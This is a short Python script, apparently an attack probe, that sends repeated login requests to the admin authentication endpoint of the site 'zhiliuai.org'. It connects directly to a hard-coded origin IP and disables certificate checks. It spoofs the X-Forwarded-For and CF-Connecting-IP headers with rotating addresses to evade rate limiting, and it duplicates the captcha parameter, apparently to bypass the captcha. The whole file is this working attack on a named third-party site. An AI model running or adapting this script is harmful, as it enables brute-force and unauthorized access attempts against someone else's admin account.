import socket, ssl, http.client, time
IP="104.207.77.214"
def post(path, body, headers):
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    s=ctx.wrap_socket(socket.create_connection((IP,443),timeout=10), server_hostname="zhiliuai.org")
    c=http.client.HTTPConnection(IP,443,timeout=10); c.sock=s
    h={"Host":"zhiliuai.org","User-Agent":"Mozilla/5.0","Connection":"close","Content-Type":"application/x-www-form-urlencoded"}
    h.update(headers)
    c.request("POST",path,body=body,headers=h)
    r=c.getresponse(); d=r.read().decode("utf-8","ignore")
    return r.status,d
for i in range(1,13):
    ip=f"203.0.113.{i}"
    body=b"email=admin%40zhiliuai.org&password=zzz&captcha=0&captcha=0"
    try:
        st,d=post("/admin/api/authentication/login",body,{"X-Forwarded-For":ip,"CF-Connecting-IP":ip,"Referer":"https://zhiliuai.org/admin/authentication/login","Origin":"https://zhiliuai.org"})
        print(i,st,d[:120],flush=True)
    except Exception as e:
        print(i,"ERR",str(e)[:80],flush=True)
